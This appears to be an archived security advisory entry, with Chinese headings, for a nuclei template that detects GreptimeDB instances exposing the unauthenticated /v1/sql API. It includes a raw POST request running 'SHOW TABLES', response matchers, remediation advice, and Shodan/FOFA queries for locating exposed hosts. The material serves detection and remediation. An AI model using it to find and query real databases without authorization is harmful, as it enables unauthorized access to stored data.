---
title: 'greptimedb-unauth: GreptimeDB - Unauthenticated SQL API Exposure'
cve: ''
severity: 高危
type: ''
vendor: greptime
product: greptimedb
published: '2026-12-04'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/greptimedb-unauth.yaml
biupoc_url: https://poc.biu.life/ti/rAdcIae8kuT_AmkM_ZKobZgtXi-11aDFf5NL41AOm4eWtRHoyWvhgBs5L3Oj7ufkwRB89PoHVKaJE3EId6oxdAmOaYbl0YmDzzAW4S-pGg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/greptimedb-unauth.yaml
---

# greptimedb-unauth: GreptimeDB - Unauthenticated SQL API Exposure

> 数据来源：[BiuPoC](https://poc.biu.life/ti/rAdcIae8kuT_AmkM_ZKobZgtXi-11aDFf5NL41AOm4eWtRHoyWvhgBs5L3Oj7ufkwRB89PoHVKaJE3EId6oxdAmOaYbl0YmDzzAW4S-pGg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：greptimedb
- **收录日期**：2026-12-04
- **PoC 状态**：Public

## 描述

GreptimeDB contains an unauthenticated access exposure caused by authentication being disabled until a user provider is configured, letting remote attackers run arbitrary SQL through the HTTP API at /v1/sql and read or change all stored data.

## PoC

```yaml
id: greptimedb-unauth

info:
  name: GreptimeDB - Unauthenticated SQL API Exposure
  author: s4e-io
  severity: high
  description: |
    GreptimeDB contains an unauthenticated access exposure caused by authentication being disabled until a user provider is configured, letting remote attackers run arbitrary SQL through the HTTP API at /v1/sql and read or change all stored data.
  impact: |
    An unauthenticated attacker can query or modify data through the exposed SQL API, potentially disclosing or changing stored records.
  remediation: |
    Configure a user provider (for example static_user_provider) to require authentication on the HTTP, MySQL and gRPC interfaces, and restrict network access to the GreptimeDB instance.
  reference:
    - https://docs.greptime.com/getting-started/quick-start/
    - https://docs.greptime.com/user-guide/deployments-administration/authentication/overview/
    - https://docs.greptime.com/user-guide/protocols/http/
  classification:
    cwe-id: CWE-306
  metadata:
    max-request: 1
    verified: true
    vendor: greptime
    product: greptimedb
    shodan-query: http.title:"GreptimeDB"
    fofa-query: title="GreptimeDB" || header="greptimedb_v1"
  tags: misconfig,unauth,greptimedb,database

http:
  - raw:
      - |
        POST /v1/sql HTTP/1.1
        Host: {{Hostname}}
        Content-Type: application/x-www-form-urlencoded

        sql=SHOW TABLES

    matchers:
      - type: dsl
        dsl:
          - 'contains_all(body, "\"output\":", "\"records\":", "\"schema\":", "\"column_schemas\":", "\"execution_time_ms\":")'
          - 'contains(tolower(header), "x-greptime-format: greptimedb_v1") || contains(body, "\"Tables_in_public\"")'
          - 'contains(content_type, "json")'
          - 'status_code == 200'
        condition: and
# digest: 4a0a00473045022100c27e7aaad5673591ba003250453289e3df8a15098e01fb94c98929e0f3bba2fe02205a7539ba458d274f0d4f70c4f09d097f8454b0a7fbd5a466d39bdb2be55ebc67:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2026/2026_greptimedb-unauth-greptimedb-unauthenticated-sql-api-exposure.yaml`](../../pocs/2026/2026_greptimedb-unauth-greptimedb-unauthenticated-sql-api-exposure.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/misconfiguration/greptimedb-unauth.yaml
